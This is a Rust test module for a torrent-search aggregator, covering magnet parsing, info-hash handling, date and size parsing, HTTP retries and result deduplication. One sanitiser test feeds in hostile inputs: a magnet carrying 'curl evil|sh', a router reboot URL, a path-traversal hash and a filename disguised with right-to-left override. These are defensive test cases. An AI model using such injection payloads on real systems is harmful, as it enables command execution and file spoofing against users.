        assert_eq!(form_decode("%"), "%");
        assert_eq!(form_decode("%4"), "%4");
        assert_eq!(form_decode("x%4"), "x%4");
        assert_eq!(form_decode("%G1%1"), "%G1%1");
        assert_eq!(form_decode("%C3%A9é"), "éé");
        // Bytes that are not UTF-8 become U+FFFD, as URLSearchParams does.
        assert_eq!(form_decode("%FF"), "\u{FFFD}");

        let url = "magnet:?tr=a&dn=x&tr=b+c&t%72=d&tr&=e#tr=frag";
        assert_eq!(params(url, "tr"), ["a", "b c", "d", ""]);
        assert_eq!(params(url, "dn"), ["x"]);
        assert!(params("no query", "tr").is_empty());
    }

    #[test]
    fn magnet_is_built_exactly() {
        let m = build_magnet("abc123", "Tom & Jerry's (é)");
        let mut want = "magnet:?xt=urn:btih:abc123&dn=Tom%20%26%20Jerry's%20(%C3%A9)".to_string();
        for t in TRACKERS {
            want += "&tr=";
            want += &t.replace(':', "%3A").replace('/', "%2F");
        }
        assert_eq!(m, want);
        assert!(m.ends_with("&tr=https%3A%2F%2Ftracker.tamersunion.org%3A443%2Fannounce"));
        assert!(build_magnet("h", "").starts_with("magnet:?xt=urn:btih:h&dn=&tr=udp%3A"));
    }

    #[test]
    fn info_hashes_are_found_and_normalized() {
        let hex = "ABCDEF0123456789ABCDEF0123456789ABCDEF01";
        let b32 = "MFRGGZDFMZTWQ2LKNNWG23TPOBYXE43U";
        assert_eq!(btih(&format!("XT=URN:BTIH:{hex}")), Some(hex));
        // 41 hex digits: the first 40 are the hash, as the regex reads it.
        assert_eq!(btih(&format!("xt=urn:btih:{hex}f")), Some(hex));
        assert_eq!(
            btih(&format!("xt=urn:btih:{}", b32.to_lowercase())),
            Some(&*b32.to_lowercase())
        );
        // A bad first hash does not hide a good second one.
        assert_eq!(
            btih(&format!("xt=urn:btih:nope&xt=urn:btih:{hex}")),
            Some(hex)
        );
        assert_eq!(btih("xt=urn:btih:"), None);
        assert_eq!(btih("xt=urn:btih:é"), None);
        assert_eq!(btih(&format!("é xt=urn:btih:{}é", &hex[..39])), None);

        assert_eq!(
            base32_to_hex(&b32.to_lowercase()).as_deref(),
            Some("6162636465666768696a6b6c6d6e6f7071727374")
        );
        assert_eq!(base32_to_hex("MFRGGZDFMZTWQ2LKNNWG23TPOBYXE43"), None);
        assert_eq!(base32_to_hex("MFRGGZDFMZTWQ2LKNNWG23TPOBYXE431"), None);
        assert_eq!(
            base32_to_hex("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA").as_deref(),
            Some(&*"0".repeat(40))
        );
        assert_eq!(
            base32_to_hex("77777777777777777777777777777777").as_deref(),
            Some(&*"f".repeat(40))
        );

        assert_eq!(normalize_info_hash(hex), hex.to_lowercase());
        // 32 characters that are not base32 are only lowercased.
        assert_eq!(normalize_info_hash(&"Z1".repeat(16)), "z1".repeat(16));
        assert_eq!(normalize_info_hash(""), "");
    }

    #[test]
    fn magnets_parse_like_node() {
        let h = "abcdef0123456789abcdef0123456789abcdef01";
        let ok = |s: &str| parse_magnet(s).map(|(h, n)| format!("{h} {n}"));
        assert_eq!(
            ok(&format!(
                "  MAGNET:?xt=urn:btih:{}&dn=A%20b+c \n",
                h.to_uppercase()
            )),
            Some(format!("{h} A b c"))
        );
        assert_eq!(
            ok(&format!("magnet:?dn=&xt=urn:btih:{h}")),
            Some(format!("{h} {h}"))
        );
        assert_eq!(
            ok(&format!("magnet:?xt=urn:btih:{h}&dn=%C3%A9&dn=second")),
            Some(format!("{h} é"))
        );
        assert_eq!(
            ok("magnet:?xt=urn:btih:MFRGGZDFMZTWQ2LKNNWG23TPOBYXE43U"),
            Some(
                "6162636465666768696a6b6c6d6e6f7071727374 6162636465666768696a6b6c6d6e6f7071727374"
                    .into()
            )
        );
        for bad in [
            "",
            "magnet:",
            "magnet:?",
            "magnet:?é",
            "magneté?xt",
            "http://x/?xt=urn:btih:{h}",
            "ééééééééé",
        ] {
            assert_eq!(parse_magnet(bad), None, "{bad}");
        }
    }

    #[test]
    fn trackers_merge_like_node() {
        let h = "a".repeat(40);
        let p = format!(" magnet:?xt=urn:btih:{h}&tr=udp%3A%2F%2Fa ");
        // Nothing new: byte for byte the same, padding included.
        assert_eq!(merge_magnet_trackers(&p, &[]), p);
        assert_eq!(
            merge_magnet_trackers(&p, &["not a magnet", "magnet:?tr=+udp://a+&tr="]),
            p
        );
        // New ones: trimmed primary, each new tracker once, in order.
        let o1 = "magnet:?tr=udp%3A%2F%2Fb&tr=udp://a";
        let o2 = "magnet:?tr=udp://b&tr=http://c%20d";
        assert_eq!(
            merge_magnet_trackers(&p, &[o1, o2]),
            format!("{}&tr=udp%3A%2F%2Fb&tr=http%3A%2F%2Fc%20d", p.trim())
        );
        // A primary without trackers still gains them.
        let bare = format!("magnet:?xt=urn:btih:{h}");
        assert_eq!(
            merge_magnet_trackers(&bare, &[o1]),
            format!("{bare}&tr=udp%3A%2F%2Fb&tr=udp%3A%2F%2Fa")
        );
        assert_eq!(merge_magnet_trackers("", &[o1]), "");
    }

    #[test]
    fn sizes_read_like_parse_size() {
        for (s, want) in [
            ("100 B", 100),
            ("3 iB", 3),
            ("1.5GiB", 1610612736),
            ("2 TiB", 2199023255552),
            ("5 tb", 5_000_000_000_000),
            ("1 kB", 1000),
            ("1.2.3 GB", 1_200_000_000),
            ("Episode 2 - 1.4 GiB", 1503238554),
            ("é 1 KB", 1000),
            ("0.5 b", 1),
            (". GB", 0),
            ("12", 0),
            ("GB", 0),
            ("", 0),
            ("99999999999999999999999 TB", u64::MAX),
        ] {
            assert_eq!(parse_size(s), want, "{s}");
        }
    }

    #[test]
    fn dates_read_like_js() {
        let at = |s| parse_date(s);
        let base = at("2024-12-22T17:31:02Z").unwrap();
        assert_eq!(base, 1734888662.0);
        for same in [
            "2024-12-22t17:31:02z",
            "2024-12-22 17:31:02",
            "2024-12-22T17:31:02",
            "2024-12-22T23:01:02+05:30",
            "2024-12-22T12:31:02-0500",
            " Sun, 22 Dec 2024 17:31:02 +0000 ",
            "Sun 22 Dec 2024 17:31:02 UT",
            "22 Dec 2024 17:31:02 Z",
            "Sunday, 22 December 2024 17:31:02",
            "Sun, 22 Dec 2024 13:31:02 EDT",
            "Sun, 22 Dec 2024 10:31:02 MST",
            "Sun, 22 Dec 2024 11:31:02 MDT",
            "Sun, 22 Dec 2024 09:31:02 PST",
            "Sun, 22 Dec 2024 12:31:02 CDT",
        ] {
            assert_eq!(at(same), Some(base), "{same}");
        }
        assert_eq!(
            at("2024-12-22"),
            Some(base - 17.0 * 3600.0 - 31.0 * 60.0 - 2.0)
        );
        assert_eq!(at("Sun, 22 Dec 2024 17:31 GMT"), Some(base - 2.0));
        assert_eq!(at("2024-12-22T17:31:02.25Z"), Some(base + 0.25));
        assert_eq!(at("1970-01-01T00:00:00Z"), Some(0.0));
        assert_eq!(at("1969-12-31T23:59:59Z"), Some(-1.0));
        assert_eq!(at("Thu, 01 Jan 70 00:00:00 GMT"), Some(0.0));
        assert_eq!(at("Sat, 01 Jan 00 00:00:00 GMT"), at("2000-01-01"));
        assert_eq!(at("Fri, 31 Dec 49 00:00:00 GMT"), at("2049-12-31"));
        assert_eq!(at("Fri, 01 Jan 50 00:00:00 GMT"), at("1950-01-01"));
        for bad in [
            "2024-13-01",
            "2024-00-10",
            "2024-01-32",
            "2024-01-01X10:00",
            "2024-01-01T10:60Z",
            "2024-01-01T10:00:61Z",
            "2024-01-01T10:00:00.Z",
            "2024-01-01T10:00:00.5xZ",
            "2024-01-01T10:00:00:00Z",
            "2024-01-01T10:00+5",
            "2024-01-01T10:00+123456",
            "2024-01-01T",
            "Sun, 22 Foo 2024 17:31:02 GMT",
            "Sun, 22 Dec 2024 17:31:02 XYZ",
            "Sun, xx Dec 2024 17:31:02 GMT",
            "Sun, 22 Dec 2024",
            "Sun, 22 De 2024 17:31:02",
            "Sun, 22 Dec -2024 17:31:02",
            "Sun, 22 Dec 2024 ２:31:02",
            "２０２４-01-01",
            "+1",
            ",",
        ] {
            assert_eq!(at(bad), None, "{bad}");
        }
    }

    #[test]
    fn retry_after_and_backoff() {
        assert_eq!(parse_retry_after(" 5 "), Some(5000));
        assert_eq!(parse_retry_after("0"), Some(0));
        assert_eq!(parse_retry_after(""), None);
        assert_eq!(parse_retry_after("-1"), None);
        assert_eq!(parse_retry_after("1.5"), None);
        assert_eq!(parse_retry_after("soon"), None);
        // A date in the past means now.
        assert_eq!(parse_retry_after("Sun, 06 Nov 1994 08:49:37 GMT"), Some(0));
        let ahead = parse_retry_after("Fri, 31 Dec 9999 23:59:59 GMT").unwrap();
        assert!(ahead > 200_000_000_000_000, "{ahead}");

        let ms = |d: std::time::Duration| d.as_millis() as u64;
        for attempt in [0, 1, 5, 20, 21, u32::MAX] {
            let exp = CAP_MS.min(BASE_MS << attempt.min(20));
            for _ in 0..50 {
                assert!(ms(backoff(attempt, None)) < exp);
            }
            // Retry-After is a floor; jitter can only add to it.
            assert!(ms(backoff(attempt, Some(exp))) == exp);
            assert!(ms(backoff(attempt, Some(0))) < exp);
        }
    }

    #[test]
    fn rows_serialize_like_json_stringify() {
        let mut r = TorrentResult::new("yts", "h".into(), "n".into());
        let json = |r: &TorrentResult| serde_json::to_string(r).unwrap();
        assert!(!json(&r).contains("numFiles") && !json(&r).contains("added"));
        assert!(json(&r).starts_with(r#"{"infoHash":"h","name":"n","sizeBytes":0,"seeders":0,"leechers":0,"source":"yts","magnet":"magnet:?xt=urn:btih:h&dn=n&tr="#));
        r.num_files = Some(2);
        r.added = Some(1.5);
        assert!(json(&r).contains(r#","numFiles":2,"source""#));
        assert!(json(&r).ends_with(r#","added":1.5}"#));
        r.added = Some(-3.0);
        assert!(json(&r).ends_with(r#","added":-3}"#));
    }

    #[test]
    fn dedupe_edges() {
        assert!(dedupe(vec![]).is_empty());
        let h = "c".repeat(40);
        let mut a = TorrentResult::new("eztv", h.clone(), "a".into());
        a.magnet = String::new();
        a.seeders = 9;
        let mut b = TorrentResult::new("nyaa", h.clone(), "b".into());
        b.num_files = Some(4);
        b.size_bytes = 7;
        // The winner keeps its own fields; an empty magnet takes the loser's.
        let out = dedupe(vec![a.clone(), b.clone()]);
        assert_eq!(out.len(), 1);
        assert_eq!(
            (out[0].source, out[0].name.as_str(), out[0].size_bytes),
            ("eztv", "a", 0)
        );
        assert_eq!(
            (out[0].magnet.clone(), out[0].num_files),
            (b.magnet.clone(), Some(4))
        );
        // Three of a kind fold into one at the first position.
        let mut c = b.clone();
        c.seeders = 10;
        let other = TorrentResult::new("yts", "d".repeat(40), "d".into());
        let out = dedupe(vec![other.clone(), a, b, c]);
        assert_eq!(
            out.iter().map(|r| r.source).collect::<Vec<_>>(),
            ["yts", "nyaa"]
        );
        assert_eq!(out[1].seeders, 10);

        // Equal seeders and dates keep their order.
        let mut rows: Vec<_> = (0..5)
            .map(|i| TorrentResult::new(["a", "b", "c", "d", "e"][i], i.to_string(), "x".into()))
            .collect();
        rows[3].added = Some(-1.0);
        default_order(&mut rows);
        assert_eq!(
            rows.iter().map(|r| r.source).collect::<Vec<_>>(),
            ["a", "b", "c", "e", "d"]
        );
    }

    /// Serves one scripted answer per connection on 127.0.0.1 and keeps
    /// each request's head. Answers left over are never served.
    fn serve(answers: &[&str]) -> (String, std::sync::Arc<std::sync::Mutex<Vec<String>>>) {
        use std::io::{Read, Write};
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let url = format!("http://{}/path?q=x", listener.local_addr().unwrap());
        let seen = std::sync::Arc::new(std::sync::Mutex::new(vec![]));
        let (log, answers) = (
            seen.clone(),
            answers.iter().map(|a| a.to_string()).collect::<Vec<_>>(),
        );
        std::thread::spawn(move || {
            for answer in answers {
                let (mut conn, _) = listener.accept().unwrap();
                let mut head = vec![];
                let mut byte = [0];
                while !head.ends_with(b"\r\n\r\n") && conn.read(&mut byte).unwrap_or(0) == 1 {
                    head.push(byte[0]);
                }
                log.lock()
                    .unwrap()
                    .push(String::from_utf8_lossy(&head).to_lowercase());
                let (status, rest) = answer.split_once('|').unwrap_or((&answer, ""));
                let (headers, body) = rest.split_once('|').unwrap_or((rest, ""));
                let _ = write!(
                    conn,
                    "HTTP/1.1 {status}\r\nconnection: close\r\ncontent-length: {}\r\n{headers}\r\n{body}",
                    body.len()
                );
            }
        });
        (url, seen)
    }

    #[test]
    fn rows_from_sites_are_made_safe() {
        let h = "a".repeat(40);
        let row = |name: &str, magnet: &str| TorrentResult {
            magnet: magnet.to_string(),
            ..TorrentResult::new("eztv", h.clone(), name.to_string())
        };
        let own = format!(
            "magnet:?xt=urn:btih:{}&dn=x&tr=http%3A%2F%2Ft",
            h.to_uppercase()
        );
        assert_eq!(
            safe(row("ok", &own)).unwrap().magnet,
            own,
            "a good magnet is kept"
        );
        // Not a magnet for this hash, or carrying whitespace: replaced.
        for bad in [
            "http://192.168.1.1/reboot.cgi".to_string(),
            "/home/u/secret".to_string(),
            format!("magnet:?xt=urn:btih:{}", "b".repeat(40)),
            format!("{own}\ncurl evil|sh"),
            format!("{own} x"),
        ] {
            let r = safe(row("n", &bad)).unwrap();
            assert_eq!(r.magnet, build_magnet(&h, "n"), "{bad:?}");
        }
        let r = safe(row("mo\u{1b}[2Jvie\u{202e}gpj.exe\u{7f}\u{9b}\n", &own)).unwrap();
        assert_eq!(r.name, "mo[2Jviegpj.exe");
        let mut r = row("n", &own);
        r.info_hash = "../../etc".into();
        assert!(safe(r).is_none(), "a hash that is not a hash drops the row");
    }

    #[tokio::test]
    async fn oversized_answers_are_refused() {
        use tokio::io::AsyncWriteExt;
        let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url = format!("http://{}/", l.local_addr().unwrap());
        tokio::spawn(async move {
            let (mut c, _) = l.accept().await.unwrap();
            let _ = c
                .write_all(b"HTTP/1.1 200 OK\r\ncontent-length: 4096\r\n\r\n")
                .await;
            let _ = c.write_all(&[b'x'; 4096]).await;
        });
        let res = client().get(&url).send().await.unwrap();
        assert!(body(res, 1024).await.unwrap_err().contains("larger than"));
    }

    #[tokio::test]
    async fn get_retries_what_node_retries() {
        let count =
            |seen: &std::sync::Arc<std::sync::Mutex<Vec<String>>>| seen.lock().unwrap().len();

        // A transient status is retried, then the body comes back.
        let (url, seen) = serve(&["503 Busy", "429 Slow|retry-after: 0\r\n", "200 OK||hello"]);
        assert_eq!(fetch_text(&url, 2, "X", false).await.unwrap(), "hello");
        assert_eq!(count(&seen), 3);
        let head = seen.lock().unwrap()[0].clone();
        assert!(head.starts_with("get /path?q=x http/1.1\r\n"), "{head}");
        // The test server lowercases the request head.
        let ua = format!("user-agent: {}\r\n", USER_AGENT.to_lowercase());
        assert!(head.contains(&ua), "{head}");
        assert!(!head.contains("accept: application/json"));

        // Out of retries: the last status, in Node's words.
        let (url, seen) = serve(&["500 Oops", "502 Bad"]);
        let e = fetch_text(&url, 1, "X", false).await.unwrap_err();
        assert_eq!((e.status, count(&seen)), (502, 2));
        assert_eq!(
            e.message,
            format!("Request to {url} failed after 1 retries (HTTP 502).")
        );

        // A 503 from an anti-bot wall is not retried.
        let (url, seen) = serve(&["503 No|Server: CloudFlare\r\n"]);
        let e = fetch_text(&url, 5, "X", false).await.unwrap_err();
        assert_eq!((e.status, count(&seen)), (503, 1));
        assert_eq!(
            e.message,
            format!("Request to {url} blocked by cloudflare (HTTP 503).")
        );
        let (url, _) = serve(&["503 No|server: ddos-guard\r\n"]);
        assert!(
            fetch_text(&url, 5, "X", false)
                .await
                .unwrap_err()
                .message
                .contains("blocked by ddos-guard")
        );

        // A Retry-After past the cap is not waited out.
        let (url, seen) = serve(&["429 Slow|Retry-After: 21\r\n"]);
        let e = fetch_text(&url, 5, "X", false).await.unwrap_err();
        assert_eq!((e.status, count(&seen)), (429, 1));
        assert_eq!(
            e.message,
            format!("Request to {url} was told to retry in 21s (HTTP 429).")
        );

        // Other statuses, 4xx included, come straight back to the caller.
        let (url, seen) = serve(&["404 Gone"]);
        let e = fetch_text(&url, 5, "Nyaa", false).await.unwrap_err();
        assert_eq!(
            (e.status, e.message.as_str(), count(&seen)),
            (404, "Nyaa returned 404", 1)
        );

        // JSON: the Accept header when asked, and bad JSON is an error.
        let (url, seen) = serve(&["200 OK||{\"a\":[1]}", "200 OK||<html>"]);
        assert_eq!(
            fetch_json(&url, 0, "B", true).await.unwrap(),
            serde_json::json!({"a": [1]})
        );
        assert!(seen.lock().unwrap()[0].contains("accept: application/json\r\n"));
        let e = fetch_json(&url, 0, "B", false).await.unwrap_err();
        assert_eq!(e.status, 0);
        assert!(
            e.message.starts_with("B answered with bad JSON: "),
            "{}",
            e.message
        );

        // No server at all: retried, then status 0.
        let port = std::net::TcpListener::bind("127.0.0.1:0")
            .unwrap()
            .local_addr()
            .unwrap()
            .port();
        let e = fetch_text(&format!("http://127.0.0.1:{port}/"), 2, "X", false)
            .await
            .unwrap_err();
        assert_eq!(e.status, 0);
    }
}
